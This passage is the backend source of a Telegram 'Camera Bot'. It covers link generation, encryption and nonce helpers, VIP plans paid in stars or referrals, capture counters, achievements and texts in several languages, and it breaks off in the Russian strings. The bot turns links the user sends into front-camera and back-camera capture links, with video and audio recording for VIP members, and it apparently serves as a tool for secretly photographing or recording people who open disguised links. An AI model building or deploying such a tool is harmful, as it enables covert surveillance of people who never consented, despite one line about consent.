const express = require('express');
const bodyParser = require('body-parser');
const TelegramBot = require('node-telegram-bot-api');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

// ==========================================
// 1. Constants and Configuration
// ==========================================
const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN_ID = parseInt(process.env.ADMIN_ID); // Make sure this is a string
const BOT_URL = process.env.BOT_URL;

// Encryption keys - change these to your own random values
const ENCRYPTION_KEY = process.env.ENCRYPTION_KEY; // 32 bytes for AES-256
const ENCRYPTION_IV = process.env.ENCRYPTION_IV; // 16 bytes
const HMAC_SECRET = process.env.HMAC_SECRET; // 32 bytes
const NONCE_SECRET = process.env.NONCE_SECRET; // 32 bytes

const DATA_DIR = path.join(__dirname, 'data');
const USERS_FILE = path.join(DATA_DIR, 'users.json');
const SETTINGS_FILE = path.join(DATA_DIR, 'settings.json');
const LOG_FILE = path.join(DATA_DIR, 'bot.log');
const NONCES_USED_FILE = path.join(DATA_DIR, 'nonces_used.json');
const LINKS_FILE = path.join(DATA_DIR, 'links.json');
const SECURITY_LOG_FILE = path.join(DATA_DIR, 'security.log');

const VIP_PLANS = {
    month: { days: 30, label: { ar: 'شهر', en: '1 month' } },
    three_months: { days: 90, label: { ar: 'ثلاثة أشهر', en: '3 months' } },
    year: { days: 365, label: { ar: 'سنة', en: '1 year' } },
    lifetime: { days: 0, label: { ar: 'دائم', en: 'Lifetime' } }
};

const WELCOME_LANGUAGES = ['ar', 'en', 'hi', 'bn', 'ru'];

if (!fs.existsSync(DATA_DIR)) {
    fs.mkdirSync(DATA_DIR, { recursive: true });
}

const bot = new TelegramBot(BOT_TOKEN, { webHook: false });
const app = express();

// ==========================================
// 2. Helper Functions (Ported from config.php and index.php)
// ==========================================

function writeLog(message) {
    const date = new Date().toISOString().replace(/T/, ' ').replace(/\..+/, '');
    fs.appendFileSync(LOG_FILE, `[${date}] ${message}\n`);
}

// Encryption/Decryption (AES-256-CBC + HMAC)
function encryptData(data) {
    const iv = crypto.randomBytes(16);
    const cipher = crypto.createCipheriv('aes-256-cbc', Buffer.from(ENCRYPTION_KEY), iv);
    let encrypted = cipher.update(data, 'utf8', 'base64');
    encrypted += cipher.final('base64');
    const payload = iv.toString('base64') + encrypted;
    const encoded = Buffer.from(payload).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=/g, '');
    const hmac = crypto.createHmac('sha256', HMAC_SECRET).update(encoded).digest('hex').substring(0, 12);
    return `${encoded}.${hmac}`;
}

function decryptData(data) {
    const parts = data.split('.');
    if (parts.length !== 2) return false;

    const encoded = parts[0];
    const hmac = parts[1];

    const expected_hmac = crypto.createHmac('sha256', HMAC_SECRET).update(encoded).digest('hex').substring(0, 12);
    if (!crypto.timingSafeEqual(Buffer.from(expected_hmac), Buffer.from(hmac))) return false;

    const decoded = Buffer.from(encoded.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8');
    if (!decoded || decoded.length < 17) return false; // IV is 16 bytes, so decoded should be at least 17 chars

    const iv = Buffer.from(decoded.substring(0, 24), 'base64'); // Base64 encoded IV is 24 chars
    const encrypted = decoded.substring(24);

    try {
        const decipher = crypto.createDecipheriv('aes-256-cbc', Buffer.from(ENCRYPTION_KEY), iv);
        let decrypted = decipher.update(encrypted, 'base64', 'utf8');
        decrypted += decipher.final('utf8');
        return decrypted;
    } catch (e) {
        console.error('Decryption error:', e.message);
        return false;
    }
}

// Nonce System
function generateNonce() {
    const nonce = crypto.randomBytes(16).toString('hex');
    const timestamp = Math.floor(Date.now() / 1000);
    const token = `${nonce}|${timestamp}`;
    const signature = crypto.createHmac('sha256', NONCE_SECRET).update(token).digest('hex');
    return Buffer.from(`${token}|${signature}`).toString('base64');
}

function validateNonce(nonceToken, maxAge = 300) {
    try {
        const decoded = Buffer.from(nonceToken, 'base64').toString('utf8');
        if (!decoded) return false;

        const parts = decoded.split('|');
        if (parts.length !== 3) return false;

        const nonce = parts[0];
        const timestamp = parseInt(parts[1]);
        const signature = parts[2];

        // Check expiry
        if (Math.floor(Date.now() / 1000) - timestamp > maxAge) return false;

        // Verify signature
        const expected = crypto.createHmac('sha256', NONCE_SECRET).update(`${nonce}|${timestamp}`).digest('hex');
        if (!crypto.timingSafeEqual(Buffer.from(expected), Buffer.from(signature))) return false;

        // Check if nonce was already used
        let usedNonces = {};
        if (fs.existsSync(NONCES_USED_FILE)) {
            usedNonces = JSON.parse(fs.readFileSync(NONCES_USED_FILE, 'utf8'));
        }

        // Clean old nonces
        const now = Math.floor(Date.now() / 1000);
        for (const n in usedNonces) {
            if (now - usedNonces[n] > maxAge) {
                delete usedNonces[n];
            }
        }

        if (usedNonces[nonce]) return false; // Nonce already used

        usedNonces[nonce] = now;
        fs.writeFileSync(NONCES_USED_FILE, JSON.stringify(usedNonces));

        return true;
    } catch (e) {
        console.error('Nonce validation error:', e.message);
        return false;
    }
}

// Rate Limiting
const rateLimits = {};
function rateLimitCheck(identifier, max_requests = 30, window = 60) {
    const now = Math.floor(Date.now() / 1000);
    if (!rateLimits[identifier]) {
        rateLimits[identifier] = [];
    }

    // Filter out old requests
    rateLimits[identifier] = rateLimits[identifier].filter(timestamp => (now - timestamp) < window);

    if (rateLimits[identifier].length >= max_requests) {
        return false;
    }

    rateLimits[identifier].push(now);
    return true;
}

// Cooldown
const cooldowns = {};
function cooldownCheck(user_id, action = 'link', seconds = 30) {
    const key = `${user_id}_${action}`;
    const now = Math.floor(Date.now() / 1000);

    if (cooldowns[key]) {
        const lastTime = cooldowns[key];
        const remaining = seconds - (now - lastTime);
        if (remaining > 0) return remaining;
    }
    cooldowns[key] = now;
    return 0;
}

// Input Sanitization
function sanitizeInput(input) {
    if (Array.isArray(input)) {
        return input.map(sanitizeInput);
    }
    if (typeof input === 'string') {
        return input.trim().replace(/<[^>]*>?/gm, ''); // Basic strip_tags equivalent
    }
    return input;
}

// Token and Short Code Generation
function generateSecureToken(length = 32) {
    return crypto.randomBytes(Math.ceil(length / 2)).toString('hex').slice(0, length);
}

function generateShortCode(length = 10) {
    const chars = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
    let code = '';
    for (let i = 0; i < length; i++) {
        code += chars[Math.floor(Math.random() * chars.length)];
    }
    return code;
}

// Short Link Management
function saveShortLink(code, data) {
    let links = {};
    if (fs.existsSync(LINKS_FILE)) {
        links = JSON.parse(fs.readFileSync(LINKS_FILE, 'utf8'));
    }
    data.created_at = Math.floor(Date.now() / 1000);
    links[code] = data;
    fs.writeFileSync(LINKS_FILE, JSON.stringify(links, null, 2));
}

function getShortLinkData(code) {
    if (!fs.existsSync(LINKS_FILE)) return false;
    const links = JSON.parse(fs.readFileSync(LINKS_FILE, 'utf8'));
    return links[code] || false;
}
function disableVipLinksForUsers(userIds) {
    if (!userIds.size || !fs.existsSync(LINKS_FILE)) return 0;
    const links = JSON.parse(fs.readFileSync(LINKS_FILE, 'utf8')) || {};
    const now = Math.floor(Date.now() / 1000);
    let disabledCount = 0;
    for (const link of Object.values(links)) {
        if (!link || typeof link !== 'object') continue;
        const isVipFeatureLink = link.c === 'v' || link.c === 'a' || Object.prototype.hasOwnProperty.call(link, 'r');
        if (userIds.has(String(link.u)) && isVipFeatureLink && !link.disabled) {
            link.disabled = true;
            link.disabled_at = now;
            disabledCount++;
        }
    }
    fs.writeFileSync(LINKS_FILE, JSON.stringify(links, null, 2));
    return disabledCount;
}
// Media Data Validation
function validateMediaData(media_data, max_size_mb = 15) {
    // Estimate size (base64 is ~1.33 times larger than binary)
    const size_bytes = (media_data.length * 0.75);
    const max_bytes = max_size_mb * 1024 * 1024;
    if (size_bytes > max_bytes) return false;

    if (!/^data:(image|video|audio)\/[a-zA-Z0-9]+;base64,/.test(media_data)) {
        return false;
    }
    return true;
}

// Security Logging
function logSecurity(event, details = '') {
    const log_file = SECURITY_LOG_FILE;
    const ip = 'unknown'; // In Node.js, get from req.ip
    const time = new Date().toISOString().replace(/T/, ' ').replace(/\..+/, '');
    const ua = 'unknown'; // In Node.js, get from req.headers['user-agent']
    const entry = `[${time}] [${ip}] [${ua}] ${event}: ${details}\n`;
    fs.appendFileSync(log_file, entry);

    // Keep log file manageable (simple truncation for now)
    if (fs.existsSync(log_file) && fs.statSync(log_file).size > 5 * 1024 * 1024) {
        const lines = fs.readFileSync(log_file, 'utf8').split('\n');
        const last1000Lines = lines.slice(-1000);
        fs.writeFileSync(log_file, last1000Lines.join('\n'));
    }
}

// Security Headers (will be set by Express middleware)
function setSecurityHeaders(res) {
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-XSS-Protection', '1; mode=block');
    res.setHeader('Referrer-Policy', 'no-referrer');
    res.setHeader('Permissions-Policy', 'camera=*, microphone=*, geolocation=()');
    res.setHeader("Content-Security-Policy", "default-src 'self' 'unsafe-inline' 'unsafe-eval' data: blob:;");
}

// ==========================================
// 3. Data Management (Ported from index.php)
// ==========================================

function loadUsers() {
    if (fs.existsSync(USERS_FILE)) {
        const content = fs.readFileSync(USERS_FILE, 'utf8');
        return JSON.parse(content) || {};
    }
    return {};
}

function saveUsers(users) {
    fs.writeFileSync(USERS_FILE, JSON.stringify(users, null, 2));
}

function getUser(userId) {
    const users = loadUsers();
    return users[userId] || null;
}

function updateUser(userId, data) {
    const users = loadUsers();
    if (!users[userId]) {
        users[userId] = {
            id: userId,
            joined_at: Math.floor(Date.now() / 1000),
            agreed_terms: false,
            lang: 'ar',
            lang_selected: false,
            is_vip: false,
            stars: 0,
            referrals: 0,
            invited_by: null,
            referral_credited: false,
            is_banned: false,
            state: 'none',
            last_daily: 0,
            total_captures: 0,
            today_captures: 0,
            today_date: '',
            achievements: [],
            level: 'bronze'
        };
    }
    Object.assign(users[userId], data);
    saveUsers(users);
    return users[userId];
}

function getDefaultSettings() {
    return {
        maintenance_mode: false,
        force_channel: null,
        vip_price_stars: 250,
        vip_price_referrals: 30,
        vip_referral_threshold: 30,
        vip_plan_prices: { month: 250, three_months: null, year: null, lifetime: null },
        vip_referrals_enabled: true,
        referral_stars: 2,
        cooldown_seconds: 30,
        vip_custom_link_description: '',
        welcome_message: '',
        welcome_messages: {},
        welcome_sticker: null,
        vip_free: false,
        vip_duration_days: 0
    };
}

function loadSettings() {
    if (fs.existsSync(SETTINGS_FILE)) {
        const content = fs.readFileSync(SETTINGS_FILE, 'utf8');
        const saved = JSON.parse(content) || {};
        const defaults = getDefaultSettings();
        const settings = {
            ...defaults,
            ...saved,
            vip_plan_prices: { ...defaults.vip_plan_prices, ...(saved.vip_plan_prices || {}) }
        };
        // Keep the existing monthly price for installations that predate the four-plan settings.
        if (!Object.prototype.hasOwnProperty.call(saved.vip_plan_prices || {}, 'month') &&
            Number.isSafeInteger(Number(saved.vip_price_stars)) && Number(saved.vip_price_stars) > 0) {
            settings.vip_plan_prices.month = Number(saved.vip_price_stars);
        }
        return settings;
    }
    return getDefaultSettings();
}

function saveSettings(settings) {
    fs.writeFileSync(SETTINGS_FILE, JSON.stringify(settings, null, 2));
}

// ==========================================
// 4. Telegram Bot API Functions (Ported from index.php)
// ==========================================

async function sendTelegramRequest(method, data = {}) {
    try {
        const https = require('https');
        const postData = JSON.stringify(data);
        return new Promise((resolve, reject) => {
            const options = {
                hostname: 'api.telegram.org',
                port: 443,
                path: `/bot${BOT_TOKEN}/${method}`,
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'Content-Length': Buffer.byteLength(postData)
                }
            };
            const req = https.request(options, (res) => {
                let responseData = '';
                res.on('data', (chunk) => { responseData += chunk; });
                res.on('end', () => {
                    try {
                        const result = JSON.parse(responseData);
                        resolve(result);
                    } catch (e) {
                        resolve({ ok: false, description: 'JSON parse error' });
                    }
                });
            });
            req.on('error', (error) => {
                writeLog(`Telegram API Error (${method}): ${error.message}`);
                resolve({ ok: false, error_code: 0, description: error.message });
            });
            req.write(postData);
            req.end();
        });
    } catch (error) {
        writeLog(`Telegram API Error (${method}): ${error.message}`);
        console.error(`Telegram API Error (${method}):`, error.message);
        return { ok: false, error_code: error.code, description: error.message };
    }
}

async function sendMessage(chat_id, text, reply_markup = null) {
    const options = {
        parse_mode: 'HTML',
        reply_markup: reply_markup ? JSON.stringify(reply_markup) : undefined
    };
    return sendTelegramRequest('sendMessage', { chat_id, text, ...options });
}

async function sendRichMessage(chat_id, html, reply_markup = null, is_rtl = false) {
    const data = {
        chat_id,
        rich_message: { html, is_rtl }
    };
    if (reply_markup) data.reply_markup = reply_markup;
    return sendTelegramRequest('sendRichMessage', data);
}

async function editMessage(chat_id, message_id, text, reply_markup = null) {
    const options = {
        parse_mode: 'HTML',
        reply_markup: reply_markup ? JSON.stringify(reply_markup) : undefined
    };
    return sendTelegramRequest('editMessageText', { chat_id, message_id, text, ...options });
}

async function answerCallbackQuery(callback_query_id, text = null, show_alert = false) {
    const data = {
        callback_query_id,
        show_alert
    };
    if (text) {
        data.text = text;
    }
    return sendTelegramRequest('answerCallbackQuery', data);
}

// ==========================================
// 5. Localization (Ported from index.php)
// ==========================================

const texts = {
    'ar': {
        'welcome': "مرحباً بك في بوت الكاميرا! 📸\nيرجى الموافقة على الشروط للبدء.",
        'agree_btn': "📝 قراءة والموافقة على الشروط",
        'choose_lang': "يرجى اختيار لغتك المفضلة:",
        'main_menu': "القائمة الرئيسية 🏠\nاختر ما تريد القيام به:",
        'front_cam': "📸 كاميرا أمامية",
        'back_cam': "📸 كاميرا خلفية",
        'custom_link': "🔗 رابط مخصص",
        'vip_section': "🌟 قسم VIP",
        'my_account': "👤 حسابي",
        'help': "❓ مساعدة",
        'terms_agreed': "تمت الموافقة على الشروط بنجاح! ✅",
        'lang_saved': "تم حفظ اللغة بنجاح! 🌐",
        'send_custom_link': "أرسل الرابط الذي تريد تحويله:",
        'custom_link_generated': "تم إنشاء الرابط المخصص بنجاح! 🎉\n\nرابط الكاميرا الأمامية:\n%s\n\nرابط الكاميرا الخلفية:\n%s",
        'vip_info': "🌟 <b>قسم VIP</b> 🌟\n\n<b>المميزات:</b>\n• تصوير فيديو حقيقي 5 ثواني 🎥\n• تسجيل صوت 10 ثواني 🎙️\n• بدون كولداون ⚡\n\n<b>طرق الشراء:</b>\n💫 %s نجمة تيلجرام\n👥 %s إحالة مؤكدة",
        'buy_vip_stars': "⭐ شراء بالنجوم (%s نجمة)",
        'buy_vip_referrals': "👥 شراء بالإحالات (%s إحالة)",
        'vip_video': "🎥 رابط فيديو (5 ثواني)",
        'vip_audio': "🎙️ رابط تسجيل صوت",
        'not_vip': "عذراً، هذه الميزة متاحة فقط لمشتركي VIP. ❌",
        'vip_purchased_referrals': "🎉 مبروك! تم تفعيل VIP بنجاح عبر الإحالات!",
        'not_enough_referrals': "❌ عدد إحالاتك غير كافي.\nلديك: %s إحالة\nالمطلوب: %s إحالة",
        'account_info': "👤 <b>معلومات حسابك</b>\n\n🆔 الآيدي: <code>%s</code>\n⭐ النقاط: %s\n👥 الإحالات: %s\n🏅 المستوى: %s\n📊 الحالة: %s\n📸 إجمالي الالتقاطات: %s",
        'share_invite': "📤 مشاركة رابط الدعوة",
        'invite_text': "📸 استخدم روابط الكاميرا أو التسجيل بموافقة واضحة من الشخص الظاهر فقط. 👇",
        'status_normal': "عادي",
        'status_vip': "VIP 🌟",
        'maintenance': "عذراً، البوت حالياً في وضع الصيانة. يرجى المحاولة لاحقاً. 🛠️",
        'banned': "عذراً، لقد تم حظرك من استخدام البوت. 🚫",
        'force_join': "عذراً، يجب عليك الاشتراك في قناة البوت أولاً لتتمكن من استخدامه. 📢",
        'join_channel': "اشترك في القناة",
        'check_join': "✅ تحقق من الاشتراك",
        'invalid_link': "رابط غير صالح. يرجى إرسال رابط صحيح يبدأ بـ http أو https.",
        'referral_link': "🔗 رابط الإحالة الخاص بك:\nhttps://t.me/%s?start=%s\n\nشارك هذا الرابط للحصول على نقاط!",
        'new_referral': "🎉 لقد قام شخص جديد بالاشتراك عبر رابطك! حصلت على نقاط.",
        'payment_success': "تم الدفع بنجاح! أنت الآن عضو VIP. 🎉",
        'payment_failed': "فشلت عملية الدفع. يرجى المحاولة مرة أخرى. ❌",
        'cooldown_msg': "⏳ يرجى الانتظار %s ثانية قبل إنشاء رابط جديد.",
        'daily_bonus': "🎁 مكافأة يومية! حصلت على نقطة إضافية. رصيدك الآن: %s",
        'achievement_unlocked': "🏆 إنجاز جديد: %s",
        'ach_first_capture': "📸 أول التقاط!",
        'ach_first_referral': "👥 أول إحالة!",
        'ach_ten_referrals': "🔥 10 إحالات!",
        'ach_fifty_referrals': "💎 50 إحالة!",
        'ach_vip_member': "🌟 عضو VIP!",
        'lang_changed': "تم تغيير اللغة بنجاح! 🌐",
        'your_id': "🆔 آيدي حسابك: <code>%s</code>"
    },
    'en': {
        'welcome': "Welcome to the Camera Bot! 📸\nPlease agree to the terms to start.",
        'agree_btn': "📝 Read and Agree to Terms",
        'choose_lang': "Please choose your preferred language:",
        'main_menu': "Main Menu 🏠\nChoose what you want to do:",
        'front_cam': "📸 Front Camera",
        'back_cam': "📸 Back Camera",
        'custom_link': "🔗 Custom Link",
        'vip_section': "🌟 VIP Section",
        'my_account': "👤 My Account",
        'help': "❓ Help",
        'terms_agreed': "Terms agreed successfully! ✅",
        'lang_saved': "Language saved successfully! 🌐",
        'send_custom_link': "Send the link you want to convert:",
        'custom_link_generated': "Custom link generated successfully! 🎉\n\nFront Camera Link:\n%s\n\nBack Camera Link:\n%s",
        'vip_info': "🌟 <b>VIP Section</b> 🌟\n\n<b>Features:</b>\n• Real 5-second video capture 🎥\n• 10-second audio recording 🎙️\n• No cooldown ⚡\n\n<b>Purchase Options:</b>\n💫 %s Telegram Stars\n👥 %s Confirmed Referrals",
        'buy_vip_stars': "⭐ Buy with Stars (%s Stars)",
        'buy_vip_referrals': "👥 Buy with Referrals (%s Referrals)",
        'vip_video': "🎥 Video Link (5 sec)",
        'vip_audio': "🎙️ Audio Recording Link",
        'not_vip': "Sorry, this feature is only available for VIP members. ❌",
        'vip_purchased_referrals': "🎉 Congratulations! VIP activated via referrals!",
        'not_enough_referrals': "❌ Not enough referrals.\nYou have: %s\nRequired: %s",
        'account_info': "👤 <b>Your Account Info</b>\n\n🆔 ID: <code>%s</code>\n⭐ Points: %s\n👥 Referrals: %s\n🏅 Level: %s\n📊 Status: %s\n📸 Total Captures: %s",
        'share_invite': "📤 Share Invite Link",
        'invite_text': "📸 Use camera and recording links only with the clear consent of the person appearing. 👇",
        'status_normal': "Normal",
        'status_vip': "VIP 🌟",
        'maintenance': "Sorry, the bot is currently in maintenance mode. Please try again later. 🛠️",
        'banned': "Sorry, you have been banned from using the bot. 🚫",
        'force_join': "Sorry, you must join the bot's channel first to use it. 📢",
        'join_channel': "Join Channel",
        'check_join': "✅ Check Subscription",
        'invalid_link': "Invalid link. Please send a valid link starting with http or https.",
        'referral_link': "🔗 Your referral link:\nhttps://t.me/%s?start=%s\n\nShare this link to get points!",
        'new_referral': "🎉 Someone joined and subscribed using your link! You got points.",
        'payment_success': "Payment successful! You are now a VIP member. 🎉",
        'payment_failed': "Payment failed. Please try again. ❌",
        'cooldown_msg': "⏳ Please wait %s seconds before creating a new link.",
        'daily_bonus': "🎁 Daily bonus! You got an extra point. Balance: %s",
        'achievement_unlocked': "🏆 New Achievement: %s",
        'ach_first_capture': "📸 First Capture!",
        'ach_first_referral': "👥 First Referral!",
        'ach_ten_referrals': "🔥 10 Referrals!",
        'ach_fifty_referrals': "💎 50 Referrals!",
        'ach_vip_member': "🌟 VIP Member!",
        'lang_changed': "Language changed successfully! 🌐",
        'your_id': "🆔 Your ID: <code>%s</code>"
    },
    'hi': {
        'welcome': "कैमरा बॉट में आपका स्वागत है! 📸\nशुरू करने के लिए कृपया शर्तों से सहमत हों।",
        'agree_btn': "📝 शर्तें पढ़ें और सहमत हों",
        'choose_lang': "कृपया अपनी पसंदीदा भाषा चुनें:",
        'main_menu': "मुख्य मेनू 🏠\nआप क्या करना चाहते हैं चुनें:",
        'front_cam': "📸 सामने का कैमरा",
        'back_cam': "📸 पीछे का कैमरा",
        'custom_link': "🔗 कस्टम लिंक",
        'vip_section': "🌟 वीआईपी अनुभाग",
        'my_account': "👤 मेरा खाता",
        'help': "❓ सहायता",
        'terms_agreed': "शर्तों पर सफलतापूर्वक सहमति हुई! ✅",
        'lang_saved': "भाषा सफलतापूर्वक सहेजी गई! 🌐",
        'send_custom_link': "वह लिंक भेजें जिसे आप कनवर्ट करना चाहते हैं:",
        'custom_link_generated': "कस्टम लिंक सफलतापूर्वक बनाया गया! 🎉\n\nसामने का कैमरा लिंक:\n%s\n\nपीछे का कैमरा लिंक:\n%s",
        'vip_info': "🌟 <b>वीआईपी अनुभाग</b> 🌟\n\n<b>विशेषताएं:</b>\n• वास्तविक 5-सेकंड वीडियो कैप्चर 🎥\n• 10-सेकंड ऑडियो रिकॉर्डिंग 🎙️\n• कोई कूलडाउन नहीं ⚡\n\n<b>खरीद विकल्प:</b>\n💫 %s टेलीग्राम सितारे\n👥 %s पुष्ट रेफरल",
        'buy_vip_stars': "⭐ सितारों से खरीदें (%s सितारे)",
        'buy_vip_referrals': "👥 रेफरल से खरीदें (%s रेफरल)",
        'vip_video': "🎥 वीडियो लिंक (5 सेकंड)",
        'vip_audio': "🎙️ ऑडियो रिकॉर्डिंग लिंक",
        'not_vip': "क्षमा करें, यह सुविधा केवल वीआईपी सदस्यों के लिए उपलब्ध है। ❌",
        'vip_purchased_referrals': "🎉 बधाई हो! रेफरल के माध्यम से वीआईपी सक्रिय हो गया!",
        'not_enough_referrals': "❌ पर्याप्त रेफरल नहीं हैं।\nआपके पास: %s रेफरल\nआवश्यक: %s रेफरल",
        'account_info': "👤 <b>आपके खाते की जानकारी</b>\n\n🆔 आईडी: <code>%s</code>\n⭐ अंक: %s\n👥 रेफरल: %s\n🏅 स्तर: %s\n📊 स्थिति: %s\n📸 कुल कैप्चर: %s",
        'share_invite': "📤 आमंत्रण लिंक साझा करें",
        'invite_text': "📸 कैमरा और रिकॉर्डिंग लिंक का उपयोग केवल संबंधित व्यक्ति की स्पष्ट सहमति से करें। 👇",
        'status_normal': "सामान्य",
        'status_vip': "वीआईपी 🌟",
        'maintenance': "क्षमा करें, बॉट वर्तमान में रखरखाव मोड में है। कृपया बाद में पुनः प्रयास करें। 🛠️",
        'banned': "क्षमा करें, आपको बॉट का उपयोग करने से प्रतिबंधित कर दिया गया है। 🚫",
        'force_join': "क्षमा करें, आपको इसका उपयोग करने के लिए पहले बॉट के चैनल में शामिल होना होगा। 📢",
        'join_channel': "चैनल में शामिल हों",
        'check_join': "✅ सदस्यता जांचें",
        'invalid_link': "अमान्य लिंक। कृपया http या https से शुरू होने वाला एक वैध लिंक भेजें।",
        'referral_link': "🔗 आपका रेफरल लिंक:\nhttps://t.me/%s?start=%s\n\nअंक प्राप्त करने के लिए इस लिंक को साझा करें!",
        'new_referral': "🎉 किसी नए व्यक्ति ने आपके लिंक का उपयोग करके सदस्यता ली है! आपको अंक मिले।",
        'payment_success': "भुगतान सफल! अब आप एक वीआईपी सदस्य हैं। 🎉",
        'payment_failed': "भुगतान विफल। कृपया पुनः प्रयास करें। ❌",
        'cooldown_msg': "⏳ नया लिंक बनाने से पहले कृपया %s सेकंड प्रतीक्षा करें।",
        'daily_bonus': "🎁 दैनिक बोनस! आपको एक अतिरिक्त अंक मिला। शेष: %s",
        'achievement_unlocked': "🏆 नई उपलब्धि: %s",
        'ach_first_capture': "📸 पहली कैप्चर!",
        'ach_first_referral': "👥 पहला रेफरल!",
        'ach_ten_referrals': "🔥 10 रेफरल!",
        'ach_fifty_referrals': "💎 50 रेफरल!",
        'ach_vip_member': "🌟 वीआईपी सदस्य!",
        'lang_changed': "भाषा सफलतापूर्वक बदल दी गई! 🌐",
        'your_id': "🆔 आपकी आईडी: <code>%s</code>"
    },
    'bn': {
        'welcome': "ক্যামেরা বটে স্বাগতম! 📸\nশুরু করতে অনুগ্রহ করে শর্তাবলীতে সম্মত হন।",
        'agree_btn': "📝 শর্তাবলী পড়ুন এবং সম্মত হন",
        'choose_lang': "অনুগ্রহ করে আপনার পছন্দের ভাষা নির্বাচন করুন:",
        'main_menu': "প্রধান মেনু 🏠\nআপনি যা করতে চান তা নির্বাচন করুন:",
        'front_cam': "📸 সামনের ক্যামেরা",
        'back_cam': "📸 পিছনের ক্যামেরা",
        'custom_link': "🔗 কাস্টম লিঙ্ক",
        'vip_section': "🌟 ভিআইপি বিভাগ",
        'my_account': "👤 আমার অ্যাকাউন্ট",
        'help': "❓ সাহায্য",
        'terms_agreed': "শর্তাবলীতে সফলভাবে সম্মত হয়েছে! ✅",
        'lang_saved': "ভাষা সফলভাবে সংরক্ষণ করা হয়েছে! 🌐",
        'send_custom_link': "আপনি যে লিঙ্কটি রূপান্তর করতে চান তা পাঠান:",
        'custom_link_generated': "কাস্টম লিঙ্ক সফলভাবে তৈরি হয়েছে! 🎉\n\nসামনের ক্যামেরার লিঙ্ক:\n%s\n\nপিছনের ক্যামেরার লিঙ্ক:\n%s",
        'vip_info': "🌟 <b>ভিআইপি বিভাগ</b> 🌟\n\n<b>বৈশিষ্ট্য:</b>\n• আসল 5-সেকেন্ড ভিডিও ক্যাপচার 🎥\n• 10-সেকেন্ড অডিও রেকর্ডিং 🎙️\n• কোন কুলডাউন নেই ⚡\n\n<b>ক্রয়ের বিকল্প:</b>\n💫 %s টেলিগ্রাম স্টার\n👥 %s নিশ্চিত রেফারেল",
        'buy_vip_stars': "⭐ স্টার দিয়ে কিনুন (%s স্টার)",
        'buy_vip_referrals': "👥 রেফারেল দিয়ে কিনুন (%s রেফারেল)",
        'vip_video': "🎥 ভিডিও লিঙ্ক (5 সেকেন্ড)",
        'vip_audio': "🎙️ অডিও রেকর্ডিং লিঙ্ক",
        'not_vip': "দুঃখিত, এই বৈশিষ্ট্যটি শুধুমাত্র ভিআইপি সদস্যদের জন্য উপলব্ধ। ❌",
        'vip_purchased_referrals': "🎉 অভিনন্দন! রেফারেলের মাধ্যমে ভিআইপি সক্রিয় হয়েছে!",
        'not_enough_referrals': "❌ পর্যাপ্ত রেফারেল নেই।\nআপনার আছে: %s রেফারেল\nপ্রয়োজন: %s রেফারেল",
        'account_info': "👤 <b>আপনার অ্যাকাউন্টের তথ্য</b>\n\n🆔 আইডি: <code>%s</code>\n⭐ পয়েন্ট: %s\n👥 রেফারেল: %s\n🏅 স্তর: %s\n📊 অবস্থা: %s\n📸 মোট ক্যাপচার: %s",
        'share_invite': "📤 আমন্ত্রণ লিঙ্ক শেয়ার করুন",
        'invite_text': "📸 ক্যামেরা ও রেকর্ডিং লিংক কেবল সংশ্লিষ্ট ব্যক্তির স্পষ্ট সম্মতিতে ব্যবহার করুন। 👇",
        'status_normal': "সাধারণ",
        'status_vip': "ভিআইপি 🌟",
        'maintenance': "দুঃখিত, বটটি বর্তমানে রক্ষণাবেক্ষণ মোডে আছে। অনুগ্রহ করে পরে আবার চেষ্টা করুন। 🛠️",
        'banned': "দুঃখিত, আপনাকে বট ব্যবহার করা থেকে নিষিদ্ধ করা হয়েছে। 🚫",
        'force_join': "দুঃখিত, এটি ব্যবহার করার জন্য আপনাকে প্রথমে বটের চ্যানেলে যোগ দিতে হবে। 📢",
        'join_channel': "চ্যানেলে যোগ দিন",
        'check_join': "✅ সদস্যতা পরীক্ষা করুন",
        'invalid_link': "অবৈধ লিঙ্ক। অনুগ্রহ করে http বা https দিয়ে শুরু হওয়া একটি বৈধ লিঙ্ক পাঠান।",
        'referral_link': "🔗 আপনার রেফারেল লিঙ্ক:\nhttps://t.me/%s?start=%s\n\nপয়েন্ট পেতে এই লিঙ্কটি শেয়ার করুন!",
        'new_referral': "🎉 আপনার লিঙ্ক ব্যবহার করে একজন নতুন ব্যক্তি যোগ দিয়েছে! আপনি পয়েন্ট পেয়েছেন।",
        'payment_success': "পেমেন্ট সফল! আপনি এখন একজন ভিআইপি সদস্য। 🎉",
        'payment_failed': "পেমেন্ট ব্যর্থ হয়েছে। অনুগ্রহ করে আবার চেষ্টা করুন। ❌",
        'cooldown_msg': "⏳ নতুন লিঙ্ক তৈরি করার আগে অনুগ্রহ করে %s সেকেন্ড অপেক্ষা করুন।",
        'daily_bonus': "🎁 দৈনিক বোনাস! আপনি একটি অতিরিক্ত পয়েন্ট পেয়েছেন। ব্যালেন্স: %s",
        'achievement_unlocked': "🏆 নতুন অর্জন: %s",
        'ach_first_capture': "📸 প্রথম ক্যাপচার!",
        'ach_first_referral': "👥 প্রথম রেফারেল!",
        'ach_ten_referrals': "🔥 10 রেফারেল!",
        'ach_fifty_referrals': "💎 50 রেফারেল!",
        'ach_vip_member': "🌟 ভিআইপি সদস্য!",
        'lang_changed': "ভাষা সফলভাবে পরিবর্তন করা হয়েছে! 🌐",
        'your_id': "🆔 আপনার আইডি: <code>%s</code>"
    },
    'ru': {
        'welcome': "Добро пожаловать в камеру-бот! 📸\nПожалуйста, согласитесь с условиями, чтобы начать.",
        'agree_btn': "📝 Прочитать и согласиться с условиями",
        'choose_lang': "Пожалуйста, выберите предпочитаемый язык:",
        'main_menu': "Главное меню 🏠\nВыберите, что вы хотите сделать:",
        'front_cam': "📸 Фронтальная камера",
        'back_cam': "📸 Задняя камера",
        'custom_link': "🔗 Пользовательская ссылка",
        'vip_section': "🌟 VIP раздел",
        'my_account': "👤 Мой аккаунт",
        'help': "❓ Помощь",
        'terms_agreed': "Условия успешно согласованы! ✅",
        'lang_saved': "Язык успешно сохранен! 🌐",
        'send_custom_link': "Отправьте ссылку, которую вы хотите преобразовать:",
